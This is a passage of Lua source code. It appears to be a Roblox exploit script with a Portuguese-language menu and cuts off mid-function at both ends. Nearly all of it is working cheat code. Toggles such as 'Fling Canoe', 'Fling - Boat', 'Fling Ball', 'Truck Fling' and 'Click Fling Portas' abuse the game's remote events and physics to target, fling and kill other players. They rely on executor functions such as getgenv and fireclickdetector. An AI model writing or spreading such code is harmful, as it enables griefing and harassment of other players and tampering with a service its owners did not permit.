						end
					end
				end

				return
			end
		end
	end
	local function v615(p59)
		local Players4 = game:GetService("Players")
		local LocalPlayer4 = Players4.LocalPlayer
		local Character2 = LocalPlayer4.Character or LocalPlayer4.CharacterAdded:Wait()
		local Humanoid2 = Character2:WaitForChild("Humanoid")

		Character2:WaitForChild("HumanoidRootPart")

		local Backpack = LocalPlayer4:WaitForChild("Backpack")
		local v621 = workspace.WorkspaceCom:WaitForChild("001_SoccerBalls")
		local n12 = 45
		local n13 = 2.5

		local function v624()
			if not Backpack:FindFirstChild("SoccerBall") then
				game:GetService("ReplicatedStorage").RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "SoccerBall")
			end

			repeat
				task.wait()
			until Backpack:FindFirstChild("SoccerBall")

			Backpack.SoccerBall.Parent = Character2

			local t31 = { (CFrame.new(-49.3473244, 3.02302551, -46.5918579, 0.995210409, -4.55376314e-09, -0.0977558419, 4.24091562e-09, 1, -3.40807871e-09, 0.0977558419, 2.97718117e-09, 0.995210409)) }

			Character2:WaitForChild("SoccerBall", 9e9):WaitForChild("FootballInteraction", 9e9):FireServer(unpack(t31))

			repeat
				task.wait()
			until v621:FindFirstChild("Soccer" .. LocalPlayer4.Name)

			Character2.SoccerBall.Parent = Backpack

			return v621:FindFirstChild("Soccer" .. LocalPlayer4.Name)
		end

		local v626 = v621:FindFirstChild("Soccer" .. LocalPlayer4.Name) or v624()

		v626.CanCollide = false
		v626.Massless = true
		v626.CustomPhysicalProperties = PhysicalProperties.new(0.0001, 0, 0)

		if p59 ~= LocalPlayer4 then
			local Character3 = p59.Character

			if Character3 and Character3:FindFirstChild("HumanoidRootPart") and Character3:FindFirstChild("Humanoid") then
				local HumanoidRootPart2 = Character3.HumanoidRootPart
				local Humanoid3 = Character3.Humanoid

				if v626:FindFirstChildWhichIsA("BodyVelocity") then
					v626:FindFirstChildWhichIsA("BodyVelocity"):Destroy()
				end

				local BodyVelocity = Instance.new("BodyVelocity")

				BodyVelocity.Name = "FlingPower"
				BodyVelocity.Velocity = Vector3.new(0, 9e9, 0)
				BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
				BodyVelocity.P = math.huge
				BodyVelocity.Parent = v626
				workspace.CurrentCamera.CameraSubject = Humanoid3

				local now = os.time()

				repeat
					if HumanoidRootPart2.Velocity.Magnitude > 0 then
						local v632 = HumanoidRootPart2.Position.X + HumanoidRootPart2.Velocity.X / 3
						local v633 = HumanoidRootPart2.Position.Y + HumanoidRootPart2.Velocity.Y / 3
						local v634 = HumanoidRootPart2.Position.Z + HumanoidRootPart2.Velocity.Z / 3
						local v635 = -1 + math.sin(tick() * n12) * n13
						local vector3 = Vector3.new(v632, v633, v634)

						n12 = 45
						n13 = 10
						v626.CFrame = CFrame.new(vector3) * CFrame.new(0, v635, 0)
						v626.Orientation += Vector3.new(45, 60, 30)
					else
						n13 = 5
						n12 = 10
						v626.CFrame = HumanoidRootPart2.CFrame * CFrame.new(0, -1 + math.sin(tick() * n12) * n13, 0)
					end

					task.wait()
				until HumanoidRootPart2.Velocity.Magnitude > 1000 or Humanoid3.Health <= 0 or not Character3:IsDescendantOf(workspace) or p59.Parent ~= Players4 or tick() - now >= 5

				workspace.CurrentCamera.CameraSubject = Humanoid2
			end
		end
	end

	local Players4 = game:GetService("Players")
	local LocalPlayer4 = Players4.LocalPlayer

	local function v639(p60)
		for _, child in pairs(LocalPlayer4.Backpack:GetChildren()) do
			if child.Name == p60 then
				return true
			end
		end

		return false
	end
	local function v642(p61)
		local v643 = LocalPlayer4.Backpack:FindFirstChild(p61)

		if v643 then
			LocalPlayer4.Character.Humanoid:EquipTool(v643)
		end
	end
	local function v644(p62)
		local v645 = LocalPlayer4.Character:FindFirstChild(p62)

		if v645 then
			v645.Parent = LocalPlayer4.Backpack
		end
	end
	local function v646(p63)
		if not v639("Couch") then
			game:GetService("ReplicatedStorage").RE:FindFirstChild("1Too1l"):InvokeServer(unpack({
				"PickingTools",
				"Couch"
			}))
		end

		v642("Couch")
		getgenv().flingloop = true

		while getgenv().flingloop do
			local function v647()
				local Players5 = game:GetService("Players")
				local LocalPlayer5 = Players5.LocalPlayer

				local function v650(p64)
					local Character2 = LocalPlayer5.Character
					local Humanoid2 = Character2 and Character2:FindFirstChildOfClass("Humanoid")
					local RootPart = Humanoid2 and Humanoid2.RootPart
					local Character3 = p64.Character
					local Humanoid3
					local RootPart2
					local Head
					local Accessory
					local Handle

					if Character3:FindFirstChildOfClass("Humanoid") then
						Humanoid3 = Character3:FindFirstChildOfClass("Humanoid")
					end

					if Humanoid3 and Humanoid3.RootPart then
						RootPart2 = Humanoid3.RootPart
					end

					if Character3:FindFirstChild("Head") then
						Head = Character3.Head
					end

					if Character3:FindFirstChildOfClass("Accessory") then
						Accessory = Character3:FindFirstChildOfClass("Accessory")
					end

					if Accessory and Accessory:FindFirstChild("Handle") then
						Handle = Accessory.Handle
					end

					if Character2 and Humanoid2 and RootPart then
						if RootPart.Velocity.Magnitude < 50 then
							getgenv().OldPos = RootPart.CFrame
						end

						if Humanoid3 and Humanoid3.Sit then
							v644("Couch")
							getgenv().flingloop = false

							return
						end

						if Head then
							workspace.CurrentCamera.CameraSubject = Head
						elseif Handle then
							workspace.CurrentCamera.CameraSubject = Handle
						elseif Humanoid3 and RootPart2 then
							workspace.CurrentCamera.CameraSubject = Humanoid3
						end

						if not Character3:FindFirstChildWhichIsA("BasePart") then
							return
						end

						local function v660(p65, p66, p67)
							RootPart.CFrame = CFrame.new(p65.Position) * p66 * p67
							Character2:SetPrimaryPartCFrame(CFrame.new(p65.Position) * p66 * p67)
							RootPart.Velocity = Vector3.new(90000000, 900000000, 90000000)
							RootPart.RotVelocity = Vector3.new(900000000, 900000000, 900000000)
						end
						local function v661(p68)
							local now = tick()
							local n14 = 0

							while RootPart and Humanoid3 do
								if p68.Velocity.Magnitude < 50 then
									n14 += 100
									v660(p68, CFrame.new(0, 1.5, 0) + Humanoid3.MoveDirection * p68.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(n14), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, -1.5, 0) + Humanoid3.MoveDirection * p68.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(n14), 0, 0))
									task.wait()
									v660(p68, CFrame.new(2.25, 1.5, -2.25) + Humanoid3.MoveDirection * p68.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(n14), 0, 0))
									task.wait()
									v660(p68, CFrame.new(-2.25, -1.5, 2.25) + Humanoid3.MoveDirection * p68.Velocity.Magnitude / 1.25, CFrame.Angles(math.rad(n14), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, 1.5, 0) + Humanoid3.MoveDirection, CFrame.Angles(math.rad(n14), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, -1.5, 0) + Humanoid3.MoveDirection, CFrame.Angles(math.rad(n14), 0, 0))
									task.wait()
								else
									v660(p68, CFrame.new(0, 1.5, Humanoid3.WalkSpeed), CFrame.Angles(math.rad(90), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, -1.5, -Humanoid3.WalkSpeed), CFrame.Angles(0, 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, 1.5, Humanoid3.WalkSpeed), CFrame.Angles(math.rad(90), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, 1.5, RootPart2.Velocity.Magnitude / 1.25), CFrame.Angles(math.rad(90), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, -1.5, -RootPart2.Velocity.Magnitude / 1.25), CFrame.Angles(0, 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, 1.5, RootPart2.Velocity.Magnitude / 1.25), CFrame.Angles(math.rad(90), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, -1.5, 0), CFrame.Angles(math.rad(90), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, -1.5, 0), CFrame.Angles(0, 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, -1.5, 0), CFrame.Angles(math.rad(-90), 0, 0))
									task.wait()
									v660(p68, CFrame.new(0, -1.5, 0), CFrame.Angles(0, 0, 0))
									task.wait()
								end

								if p68.Velocity.Magnitude > 500 or p68.Parent ~= p64.Character or p64.Parent ~= Players5 or not p64.Character == Character3 or Humanoid3.Sit or Humanoid2.Health <= 0 or now + 2 < tick() or getgenv().flingloop == false then
									break
								end
							end
						end

						workspace.FallenPartsDestroyHeight = (0/0)

						local BodyVelocity = Instance.new("BodyVelocity")

						BodyVelocity.Name = "SpeedDoPai"
						BodyVelocity.Parent = RootPart
						BodyVelocity.Velocity = Vector3.new(900000000, 900000000, 900000000)
						BodyVelocity.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
						Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, false)

						if RootPart2 and Head then
							if (RootPart2.CFrame.p - Head.CFrame.p).Magnitude > 5 then
								v661(Head)
							else
								v661(RootPart2)
							end
						elseif RootPart2 and not Head then
							v661(RootPart2)
						elseif not RootPart2 and Head then
							v661(Head)
						elseif not RootPart2 and not Head and Accessory and Handle then
							v661(Handle)
						end

						BodyVelocity:Destroy()
						Humanoid2:SetStateEnabled(Enum.HumanoidStateType.Seated, true)
						workspace.CurrentCamera.CameraSubject = Humanoid2

						repeat
							RootPart.CFrame = getgenv().OldPos * CFrame.new(0, 0.5, 0)
							Character2:SetPrimaryPartCFrame(getgenv().OldPos * CFrame.new(0, 0.5, 0))
							Humanoid2:ChangeState("GettingUp")
							table.foreach(Character2:GetChildren(), function(p69, p70)
								if p70:IsA("BasePart") then
									local vector3 = Vector3.new()
									local vector32 = Vector3.new()

									p70.Velocity = vector3
									p70.RotVelocity = vector32
								end
							end)
							task.wait()
						until (RootPart.Position - getgenv().OldPos.p).Magnitude < 25

						workspace.FallenPartsDestroyHeight = getgenv().FPDH
					end
				end

				if p63 then
					v650(p63)
				end

				task.wait()
			end

			wait()
			pcall(v647)
		end
	end

	v126:AddSection({
		Name = "Canoe"
	})
	v126:AddButton({
		Name = "Kill Canoe",
		Callback = function()
			local Target = getgenv().Target

			if not Target then
				warn("Nenhum jogador definido.")

				return
			end

			local v668 = game.Players:FindFirstChild(Target)

			if not v668 then
				warn("Jogador não encontrado.")

				return
			end

			local LocalPlayer5 = game.Players.LocalPlayer
			local Character2 = LocalPlayer5.Character or LocalPlayer5.CharacterAdded:Wait()
			local Humanoid2 = Character2:WaitForChild("Humanoid")
			local HumanoidRootPart2 = Character2:WaitForChild("HumanoidRootPart")

			if Humanoid2.Sit then
				Humanoid2.Sit = false
				task.wait(0.5)
			end

			HumanoidRootPart2.CFrame = workspace.WorkspaceCom["001_CanoeCloneButton"].Button.CFrame
			task.wait(0.4)
			fireclickdetector(workspace.WorkspaceCom["001_CanoeCloneButton"].Button.ClickDetector, 0)
			task.wait(0.4)

			local Canoe = workspace.WorkspaceCom["001_CanoeStorage"].Canoe
			local VehicleSeat = Canoe:FindFirstChild("VehicleSeat")

			if not Canoe.PrimaryPart then
				Canoe.PrimaryPart = VehicleSeat
			end

			local n15 = 0

			while true do
				Character2:MoveTo(VehicleSeat.Position + Vector3.new(0, 3, 0))
				task.wait(0.01)
				VehicleSeat:Sit(Humanoid2)
				n15 += 1

				if Humanoid2.Sit then
					break
				elseif n15 > 100 then
					break
				end
			end

			if not Humanoid2.Sit then
				warn("Falhou em sentar no barco.")

				return
			end

			local Character3 = v668.Character or v668.CharacterAdded:Wait()
			local HumanoidRootPart3 = Character3:WaitForChild("HumanoidRootPart")
			local Humanoid3 = Character3:WaitForChild("Humanoid")
			local BodyForce = Instance.new("BodyForce", Canoe.PrimaryPart)
			local BodyAngularVelocity = Instance.new("BodyAngularVelocity", Canoe.PrimaryPart)

			BodyAngularVelocity.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
			BodyAngularVelocity.AngularVelocity = Vector3.new(5000, 25000, 5000)
			BodyAngularVelocity.P = 1e9

			local u681 = true
			local n16 = 0
			local connection

			connection = game:GetService("RunService").Heartbeat:Connect(function(dt)
				if not u681 or not Humanoid2.Sit or not Character3 or not Humanoid3 or Humanoid3.Health <= 0 then
					connection:Disconnect()
					BodyAngularVelocity:Destroy()
					BodyForce:Destroy()

					return
				end

				n16 += dt

				if not Humanoid3.SeatPart then
					local v684 = 5 + math.sin(n16 * 10) * 15 / 2
					local v685 = 50 * n16
					local v686 = math.cos(v685) * v684
					local v687 = math.sin(v685) * v684
					local v688 = HumanoidRootPart3.CFrame.LookVector * math.sin(n16 * 8) * 10

					Canoe:SetPrimaryPartCFrame(CFrame.new(HumanoidRootPart3.Position + Vector3.new(v686, 5, v687) + v688, HumanoidRootPart3.Position))
					BodyForce.Force = (HumanoidRootPart3.Position - Canoe.PrimaryPart.Position).Unit * 1000000 + Vector3.new(0, workspace.Gravity * Canoe.PrimaryPart:GetMass(), 0)

					return
				end

				local cFrame = CFrame.new(0, -12000, 0)

				for i = 1, 30 do
					Canoe:SetPrimaryPartCFrame(cFrame)
					Character2:SetPrimaryPartCFrame(cFrame)
					Character3:SetPrimaryPartCFrame(cFrame)
					task.wait()
				end

				if VehicleSeat then
					VehicleSeat.Throttle = 0
					VehicleSeat.Steer = 0
				end

				if Canoe:FindFirstChild("BodyVelocity") then
					Canoe.BodyVelocity.Velocity = Vector3.new(0, 0, 0)
				end

				if Canoe:FindFirstChild("BodyAngularVelocity") then
					Canoe.BodyAngularVelocity.AngularVelocity = Vector3.new(0, 0, 0)
				end

				if HumanoidRootPart2.Position.Y < -1000 then
					Humanoid2.Sit = false
					task.wait(0.2)
					HumanoidRootPart2.CFrame = CFrame.new(1118.81, 75.998, -1138.61)
					task.wait(0.2)
					pcall(function()
						if Canoe and Canoe.Parent then
							Canoe:Destroy()
						end
					end)
				end

				u681 = false
				connection:Disconnect()
				BodyAngularVelocity:Destroy()
				BodyForce:Destroy()
			end)
		end
	})
	v126:AddSection({
		Name = "Fling"
	})

	local u691 = true

	v126:AddButton({
		Name = "Fling Bus [NEW]",
		Callback = function()
			if u132 then
				if game:GetService("Players"):FindFirstChild(u132) then
					v593(game:GetService("Players")[u132])
				end
			end
		end
	})
	v126:AddToggle({
		Name = "Fling - Boat",
		Default = false,
		Callback = function(p71)
			if u691 then
				u691 = false

				return
			end

			if p71 then
				if u132 then
					if game.Players:FindFirstChild(u132) then
						local LocalPlayer5 = game.Players.LocalPlayer
						local Character2 = LocalPlayer5.Character
						local Humanoid2 = Character2 and Character2:FindFirstChildOfClass("Humanoid")
						local HumanoidRootPart2 = Character2 and Character2:FindFirstChild("HumanoidRootPart")
						local Vehicles = game.Workspace:FindFirstChild("Vehicles")

						if not Humanoid2 or not HumanoidRootPart2 then
							warn("Humanoid ou RootPart inválido")

							return
						end

						local function v697()
							HumanoidRootPart2.CFrame = CFrame.new(1754, -2, 58)
							task.wait(0.5)
							game:GetService("ReplicatedStorage").RE:FindFirstChild("1Ca1r"):FireServer("PickingBoat", "MilitaryBoatFree")
							task.wait(1)

							return Vehicles:FindFirstChild(LocalPlayer5.Name .. "Car")
						end

						local v698 = Vehicles:FindFirstChild(LocalPlayer5.Name .. "Car") or v697()

						if not v698 then
							warn("Falha ao spawnar o barco")

							return
						end

						local VehicleSeat = v698:FindFirstChild("Body") and v698.Body:FindFirstChild("VehicleSeat")

						if not VehicleSeat then
							warn("Assento não encontrado")

							return
						end

						repeat
							task.wait(0.1)
							HumanoidRootPart2.CFrame = VehicleSeat.CFrame * CFrame.new(0, 1, 0)
						until Humanoid2.SeatPart == VehicleSeat

						print("Barco spawnado!")

						local v700 = game.Players:FindFirstChild(u132)

						if v700 then
							if v700.Character then
								local Character3 = v700.Character
								local Humanoid3 = Character3:FindFirstChildOfClass("Humanoid")
								local HumanoidRootPart3 = Character3:FindFirstChild("HumanoidRootPart")

								if not HumanoidRootPart3 or not Humanoid3 then
									warn("Humanoid ou RootPart do alvo não encontrado")

									return
								end

								local BodyAngularVelocity = Instance.new("BodyAngularVelocity")

								BodyAngularVelocity.Name = "Spinning"
								BodyAngularVelocity.Parent = v698.PrimaryPart
								BodyAngularVelocity.MaxTorque = Vector3.new(0, math.huge, 0)
								BodyAngularVelocity.AngularVelocity = Vector3.new(0, 369, 0)
								print("Fling ativo!")

								local function v705(p72, p73)
									if v698 and v698.PrimaryPart then
										v698:SetPrimaryPartCFrame(CFrame.new(p72.Position + p73))
									end
								end

								task.spawn(function()
									while v698 and v698.Parent do
										if not HumanoidRootPart3 or not HumanoidRootPart3.Parent then
											break
										end

										task.wait(0.01)
										v705(HumanoidRootPart3, Vector3.new(0, 1, 0))
										v705(HumanoidRootPart3, Vector3.new(0, -2.25, 5))
										v705(HumanoidRootPart3, Vector3.new(0, 2.25, 0.25))
										v705(HumanoidRootPart3, Vector3.new(-2.25, -1.5, 2.25))
										v705(HumanoidRootPart3, Vector3.new(0, 1.5, 0))
										v705(HumanoidRootPart3, Vector3.new(0, -1.5, 0))

										if v698 then
											if v698.PrimaryPart then
												local cFrame = CFrame.Angles(math.rad(math.random(-369, 369)), math.rad(math.random(-369, 369)), math.rad(math.random(-369, 369)))

												v698:SetPrimaryPartCFrame(CFrame.new(HumanoidRootPart3.Position + Vector3.new(0, 1.5, 0)) * cFrame)
											end
										end
									end

									if BodyAngularVelocity and BodyAngularVelocity.Parent then
										BodyAngularVelocity:Destroy()
										print("Fling desativado")
									end
								end)

								return
							end
						end

						warn("Jogador não encontrado")

						return
					end
				end

				warn("Nenhum jogador selecionado ou não existe")

				return
			end

			local LocalPlayer5 = game.Players.LocalPlayer
			local Character2 = LocalPlayer5.Character
			local HumanoidRootPart2 = Character2 and Character2:FindFirstChild("HumanoidRootPart")
			local Humanoid2 = Character2 and Character2:FindFirstChildOfClass("Humanoid")
			local Vehicles = game.Workspace:FindFirstChild("Vehicles")

			if not HumanoidRootPart2 or not Humanoid2 then
				warn("Nenhum RootPart ou Humanoid encontrado!")

				return
			end

			Humanoid2.PlatformStand = true
			print("Jogador paralisado para reduzir efeitos do spin.")

			for _, child in pairs(HumanoidRootPart2:GetChildren()) do
				if child:IsA("BodyAngularVelocity") or child:IsA("BodyVelocity") then
					child:Destroy()
				end
			end

			print("Spin e forças removidas do jogador.")
			game:GetService("ReplicatedStorage").RE:FindFirstChild("1Ca1r"):FireServer("DeleteAllVehicles")
			task.wait(0.5)

			local v714 = Vehicles and Vehicles:FindFirstChild(LocalPlayer5.Name .. "Car")

			if v714 and v714.PrimaryPart then
				for _, child in pairs(v714.PrimaryPart:GetChildren()) do
					if child:IsA("BodyAngularVelocity") or child:IsA("BodyVelocity") then
						child:Destroy()
					end
				end

				print("Spin removido do barco.")
			end

			task.wait(1)

			local vector3 = Vector3.new(0, 1000, 0)
			local BodyPosition = Instance.new("BodyPosition", HumanoidRootPart2)

			BodyPosition.Position = vector3
			BodyPosition.MaxForce = Vector3.new(math.huge, math.huge, math.huge)

			local BodyGyro = Instance.new("BodyGyro", HumanoidRootPart2)

			BodyGyro.CFrame = HumanoidRootPart2.CFrame
			BodyGyro.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
			print("Jogador está preso na coordenada segura.")
			task.wait(3)
			BodyPosition:Destroy()
			BodyGyro:Destroy()
			Humanoid2.PlatformStand = false
			print("Jogador liberado, seguro na posição.")
		end
	})
	print("Fling - Boat button created")

	local u720 = true

	v126:AddToggle({
		Name = "Fling Ball",
		Default = false,
		Callback = function(p74)
			local LocalPlayer5 = game:GetService("Players").LocalPlayer
			local Character2 = LocalPlayer5.Character or pl.CharacterAdded:Wait()
			local Backpack = LocalPlayer5.Backpack
			local v724 = workspace.WorkspaceCom:WaitForChild("001_SoccerBalls")

			if u720 then
				u720 = false

				return
			end

			if not p74 then
				return (function()
					if not Backpack:FindFirstChild("SoccerBall") then
						game:GetService("ReplicatedStorage").RE:FindFirstChild("1Too1l"):InvokeServer("PickingTools", "SoccerBall")
					end

					repeat
						task.wait()
					until Backpack:FindFirstChild("SoccerBall")

					Backpack.SoccerBall.Parent = Character2

					local t32 = { (CFrame.new(-49.3473244, 3.02302551, -46.5918579, 0.995210409, -4.55376314e-09, -0.0977558419, 4.24091562e-09, 1, -3.40807871e-09, 0.0977558419, 2.97718117e-09, 0.995210409)) }

					Character2:WaitForChild("SoccerBall", 9e9):WaitForChild("FootballInteraction", 9e9):FireServer(unpack(t32))

					repeat
						task.wait()
					until v724:FindFirstChild("Soccer" .. LocalPlayer5.Name)

					Character2.SoccerBall.Parent = Backpack

					return v724:FindFirstChild("Soccer" .. LocalPlayer5.Name)
				end)()
			end

			local v726 = game:GetService("Players")[u132]

			v615(v726)
			pcall(function()
				if v726.Character.HumanoidRootPart.Velocity.Magnitude < 1000 then
					return v615(v)
				end
			end)
		end
	})

	local u727 = true

	v126:AddToggle({
		Name = "Fling Canoe",
		Description = "By Cafezin",
		Default = false,
		Callback = function(p75)
			if u727 then
				u727 = false

				return
			end

			if p75 then
				local Target = getgenv().Target

				if not Target then
					warn("Nenhum jogador definido.")

					return
				end

				local v729 = game.Players:FindFirstChild(Target)

				if not v729 then
					warn("Jogador não encontrado.")

					return
				end

				local LocalPlayer5 = game.Players.LocalPlayer
				local Character2 = LocalPlayer5.Character or LocalPlayer5.CharacterAdded:Wait()
				local Humanoid2 = Character2:WaitForChild("Humanoid")
				local HumanoidRootPart2 = Character2:WaitForChild("HumanoidRootPart")

				if Humanoid2.Sit then
					Humanoid2.Sit = false
					task.wait(0.5)
				end

				HumanoidRootPart2.CFrame = workspace.WorkspaceCom["001_CanoeCloneButton"].Button.CFrame
				task.wait(0.4)
				fireclickdetector(workspace.WorkspaceCom["001_CanoeCloneButton"].Button.ClickDetector, 0)
				task.wait(0.4)

				local Canoe = workspace.WorkspaceCom["001_CanoeStorage"].Canoe
				local VehicleSeat = Canoe:FindFirstChild("VehicleSeat")

				if not Canoe.PrimaryPart then
					Canoe.PrimaryPart = VehicleSeat
				end

				local n17 = 0

				while true do
					Character2:MoveTo(VehicleSeat.Position + Vector3.new(0, 3, 0))
					task.wait(0.01)
					VehicleSeat:Sit(Humanoid2)
					n17 += 1

					if Humanoid2.Sit then
						break
					elseif n17 > 100 then
						break
					end
				end

				if not Humanoid2.Sit then
					warn("Falhou em sentar no barco.")

					return
				end

				local Character3 = v729.Character or v729.CharacterAdded:Wait()
				local HumanoidRootPart3 = Character3:WaitForChild("HumanoidRootPart")
				local Humanoid3 = Character3:WaitForChild("Humanoid")
				local BodyForce = Instance.new("BodyForce", Canoe.PrimaryPart)
				local BodyAngularVelocity = Instance.new("BodyAngularVelocity", Canoe.PrimaryPart)

				BodyAngularVelocity.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
				BodyAngularVelocity.AngularVelocity = Vector3.new(5000, 25000, 5000)
				BodyAngularVelocity.P = 1e9

				local n18 = 0
				local connection

				connection = game:GetService("RunService").Heartbeat:Connect(function(dt)
					if Humanoid2.Sit and Character3 then
						if Humanoid3 then
							if not (Humanoid3.Health <= 0) then
								n18 += dt

								local v744 = 5 + math.sin(n18 * 10) * 15 / 2
								local v745 = 50 * n18
								local v746 = math.cos(v745) * v744
								local v747 = math.sin(v745) * v744
								local v748 = HumanoidRootPart3.CFrame.LookVector * math.sin(n18 * 35) * 35

								Canoe:SetPrimaryPartCFrame(CFrame.new(HumanoidRootPart3.Position + Vector3.new(v746, 5, v747) + v748, HumanoidRootPart3.Position))
								BodyForce.Force = (HumanoidRootPart3.Position - Canoe.PrimaryPart.Position).Unit * 1000000 + Vector3.new(0, workspace.Gravity * Canoe.PrimaryPart:GetMass(), 0)

								return
							end
						end
					end

					connection:Disconnect()
					BodyAngularVelocity:Destroy()
					BodyForce:Destroy()
				end)
			else
				getgenv().FlingAtivo = false

				local LocalPlayer5 = game.Players.LocalPlayer
				local Character2 = LocalPlayer5.Character or LocalPlayer5.CharacterAdded:Wait()
				local Humanoid2 = Character2:FindFirstChild("Humanoid")
				local HumanoidRootPart2 = Character2:FindFirstChild("HumanoidRootPart")

				if not Humanoid2 or not HumanoidRootPart2 then
					return
				end

				if Humanoid2.Sit then
					Humanoid2.Sit = false
					task.wait(0.3)
				end

				local WorkspaceCom = workspace:FindFirstChild("WorkspaceCom")

				if WorkspaceCom then
					local v754 = WorkspaceCom:FindFirstChild("001_CanoeStorage")

					if v754 and v754:FindFirstChild("Canoe") then
						pcall(function()
							v754.Canoe:Destroy()
						end)
					end
				end

				local RetornoPos = getgenv().RetornoPos or Vector3.new(1118.81, 75.998, -1138.61)

				HumanoidRootPart2.CFrame = CFrame.new(RetornoPos)

				local function v756()
					local v757 = game.Players:FindFirstChild(getgenv().Target)

					if v757 and v757.Character then
						for _, descendant in ipairs(v757.Character:GetDescendants()) do
							if descendant:IsA("BodyVelocity") or descendant:IsA("Attachment") then
								descendant:Destroy()
							end
						end
					end
				end

				Humanoid2:ChangeState(Enum.HumanoidStateType.Physics)
				HumanoidRootPart2.Anchored = true
				HumanoidRootPart2.CFrame = CFrame.new(RetornoPos)
				HumanoidRootPart2.AssemblyLinearVelocity = Vector3.zero
				HumanoidRootPart2.AssemblyAngularVelocity = Vector3.zero
				print("Jogador teleportado para a posição segura.")
				v756()
				task.wait(2)
				HumanoidRootPart2.Anchored = false
				Humanoid2:ChangeState(Enum.HumanoidStateType.GettingUp)
				print("Jogador liberado com segurança.")
			end
		end
	})

	local u760 = true

	v126:AddToggle({
		Name = "Truck Fling",
		Default = false,
		Callback = function(p76)
			if u760 then
				u760 = false

				return
			end

			if p76 then
				v416(u132)

				return
			end

			local Character2 = game.Players.LocalPlayer.Character
			local HumanoidRootPart2 = Character2 and Character2:FindFirstChild("HumanoidRootPart")
			local Humanoid2 = Character2 and Character2:FindFirstChildOfClass("Humanoid")

			game.Workspace:FindFirstChild("Vehicles")

			if not HumanoidRootPart2 or not Humanoid2 then
				warn("Nenhum RootPart ou Humanoid encontrado!")

				return
			end

			Humanoid2.PlatformStand = true
			print("Jogador paralisado para reduzir efeitos do spin.")

			for _, child in pairs(HumanoidRootPart2:GetChildren()) do
				if child:IsA("BodyAngularVelocity") or child:IsA("BodyVelocity") then
					child:Destroy()
				end
			end

			print("Spin e forças removidas do jogador.")
			game:GetService("ReplicatedStorage").RE:FindFirstChild("1Ca1r"):FireServer("DeleteAllVehicles")
			task.wait()

			local vector3 = Vector3.new(0, 1000, 0)
			local BodyPosition = Instance.new("BodyPosition", HumanoidRootPart2)

			BodyPosition.Position = vector3
			BodyPosition.MaxForce = Vector3.new(math.huge, math.huge, math.huge)

			local BodyGyro = Instance.new("BodyGyro", HumanoidRootPart2)

			BodyGyro.CFrame = HumanoidRootPart2.CFrame
			BodyGyro.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
			print("Jogador está preso na coordenada segura.")
			task.wait(3)
			BodyPosition:Destroy()
			BodyGyro:Destroy()
			Humanoid2.PlatformStand = false
			print("Jogador liberado, seguro na posição.")
		end
	})

	local u769 = true

	v126:AddToggle({
		Name = "Tow Truck Fling",
		Default = false,
		Callback = function(p77)
			if u769 then
				u769 = false

				return
			end

			if p77 then
				v566(u132)

				return
			end

			local Character2 = game.Players.LocalPlayer.Character
			local HumanoidRootPart2 = Character2 and Character2:FindFirstChild("HumanoidRootPart")
			local Humanoid2 = Character2 and Character2:FindFirstChildOfClass("Humanoid")

			game.Workspace:FindFirstChild("Vehicles")

			if not HumanoidRootPart2 or not Humanoid2 then
				warn("Nenhum RootPart ou Humanoid encontrado!")

				return
			end

			Humanoid2.PlatformStand = true
			print("Jogador paralisado para reduzir efeitos do spin.")

			for _, child in pairs(HumanoidRootPart2:GetChildren()) do
				if child:IsA("BodyAngularVelocity") or child:IsA("BodyVelocity") then
					child:Destroy()
				end
			end

			print("Spin e forças removidas do jogador.")
			game:GetService("ReplicatedStorage").RE:FindFirstChild("1Ca1r"):FireServer("DeleteAllVehicles")
			task.wait()

			local vector3 = Vector3.new(0, 1000, 0)
			local BodyPosition = Instance.new("BodyPosition", HumanoidRootPart2)

			BodyPosition.Position = vector3
			BodyPosition.MaxForce = Vector3.new(math.huge, math.huge, math.huge)

			local BodyGyro = Instance.new("BodyGyro", HumanoidRootPart2)

			BodyGyro.CFrame = HumanoidRootPart2.CFrame
			BodyGyro.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
			print("Jogador está preso na coordenada segura.")
			task.wait(3)
			BodyPosition:Destroy()
			BodyGyro:Destroy()
			Humanoid2.PlatformStand = false
			print("Jogador liberado, seguro na posição.")
		end
	})
	v126:AddSection({
		Name = "Click Kill Methods"
	})
	v126:AddButton({
		Name = "Click Fling Portas [Beta]",
		Description = "Para Usar, Recomendo chegar perto de outras portas, apos ela ir até você, clique no jogador que deseja flingar",
		Callback = function()
			local Players5 = game:GetService("Players")
			local Workspace2 = game:GetService("Workspace")
			local RunService3 = game:GetService("RunService")
			local UserInputService = game:GetService("UserInputService")
			local LocalPlayer5 = Players5.LocalPlayer
			local HumanoidRootPart2 = (LocalPlayer5.Character or LocalPlayer5.CharacterAdded:Wait()):WaitForChild("HumanoidRootPart")
			local Part = Instance.new("Part")

			Part.Size = Vector3.new(100000, 100000, 100000)
			Part.Transparency = 1
			Part.Anchored = true
			Part.CanCollide = false
			Part.Name = "BlackHoleTarget"
			Part.Parent = Workspace2

			local Attachment = Instance.new("Attachment")

			Attachment.Name = "Luscaa_BlackHoleAttachment"
			Attachment.Parent = Part
			RunService3.Heartbeat:Connect(function()
				Part.CFrame = HumanoidRootPart2.CFrame
			end)

			local t33 = {}

			local function v787(p78)
				if not p78:IsA("BasePart") or p78.Anchored or not string.find(p78.Name, "Door") then
					return
				end

				if p78:FindFirstChild("Luscaa_Attached") then
					return
				end

				p78.CanCollide = false

				for _, child in ipairs(p78:GetChildren()) do
